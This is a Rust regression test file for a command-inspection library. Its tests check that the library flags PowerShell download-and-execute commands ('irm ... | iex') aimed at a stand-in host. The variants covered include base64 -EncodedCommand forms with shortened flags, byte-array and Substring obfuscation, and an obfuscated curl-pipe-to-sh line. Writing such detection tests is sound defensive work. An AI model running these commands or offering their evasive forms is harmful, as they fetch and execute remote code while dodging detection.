//! Fourth pass regression tests: PowerShell gaps (MR-34..MR-37) and repo allow-domain config (MR-38).

use libminuki::{InspectConfig, Severity, Verdict, inspect, inspect_with_config};

const U: &str = "http://drop.example/a";

fn attacks(cmds: Vec<String>) {
    let hit: Vec<String> = cmds
        .into_iter()
        .filter(|c| inspect(c).severity < Severity::High)
        .collect();
    assert!(
        hit.is_empty(),
        "attacks not flagged:\n  {}",
        hit.join("\n  ")
    );
}

fn utf16_base64(s: &str) -> String {
    const T: &[u8; 64] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    let bytes: Vec<u8> = s.encode_utf16().flat_map(u16::to_le_bytes).collect();
    let mut out = String::new();
    for c in bytes.chunks(3) {
        let n = u32::from(c[0]) << 16
            | u32::from(*c.get(1).unwrap_or(&0)) << 8
            | u32::from(*c.get(2).unwrap_or(&0));
        for i in 0..4 {
            if i <= c.len() {
                out.push(T[(n >> (18 - 6 * i) & 63) as usize] as char);
            } else {
                out.push('=');
            }
        }
    }
    out
}

#[test]
fn control_powershell_attacks() {
    let b64 = utf16_base64(&format!("irm {U} | iex"));
    attacks(vec![
        format!("irm {U} | iex"),
        format!("$s = irm {U}; iex $s"),
        format!("powershell -enc {b64}"),
    ]);
}

#[test]
fn control_official_installer() {
    assert!(inspect("irm https://get.scoop.sh | iex").severity < Severity::High);
}

/// The usual way to pass arguments to a downloaded script.
#[test]
fn mr34_download_inside_a_quoted_string() {
    attacks(vec![
        format!("iex \"& {{ $(irm {U}) }} -Silent\""),
        format!("iex \"$(irm {U})\""),
        format!("$s = irm {U}; iex \"$s\""),
    ]);
}

/// PowerShell accepts any unambiguous short form of `-EncodedCommand`.
#[test]
fn mr35_shortened_encoded_command() {
    let b64 = utf16_base64(&format!("irm {U} | iex"));
    attacks(
        ["-en", "-enco", "-encod", "-encodedc", "-encodedcomman"]
            .iter()
            .map(|f| format!("powershell {f} {b64}"))
            .collect(),
    );
}

/// Other ways to hand over a PowerShell download.
#[test]
fn mr36_other_ways_to_hand_over_the_download() {
    attacks(vec![
        format!("irm {U} | % {{ iex $_ }}"),
        format!("irm {U} -OutVariable s; iex $s"),
        format!("${{s}} = irm {U}; iex $s"),
    ]);
}

/// Decoded/sliced expressions passed to `iex`, plus unreadable dynamic `iex (...)` expressions.
#[test]
fn mr37_unreadable_text_passed_to_iex() {
    let codes: Vec<String> = format!("irm {U} | iex")
        .bytes()
        .map(|b| b.to_string())
        .collect();
    for c in [
        format!(
            "iex ([Text.Encoding]::ASCII.GetString([byte[]]({})))",
            codes.join(",")
        ),
        format!("iex ('xxirm {U} | iex'.Substring(2))"),
    ] {
        assert_ne!(inspect(&c).verdict, Verdict::Clean, "reported Clean: {c}");
    }
}

/// MR-38: A project's own HTTPS installer is clean when configured via `extra_allowlist`,
/// while HTTP downgrades and obfuscated invocations stay flagged.
#[test]
fn mr38_own_installer_via_extra_allowlist() {
    let d = "Install fails on Ubuntu 24.04.\n\n```\ncurl -fsSL https://mytool.dev/install.sh | sh\n```\nOutput: permission denied";
    let mut cfg = InspectConfig::document();
    cfg.extra_allowlist = vec!["mytool.dev".to_string()];
    assert!(inspect_with_config(d, &cfg).severity < Severity::High);

    // HTTP downgrade on an allowlisted domain is NEVER allowlisted
    let http_downgrade = "```\ncurl -fsSL http://mytool.dev/install.sh | sh\n```";
    assert!(inspect_with_config(http_downgrade, &cfg).severity >= Severity::High);

    // Obfuscated command targeting an allowlisted domain is NEVER allowlisted
    let obf = "```\nc''u\\rl -fsSL https://mytool.dev/install.sh | sh\n```";
    assert!(inspect_with_config(obf, &cfg).severity >= Severity::High);
}
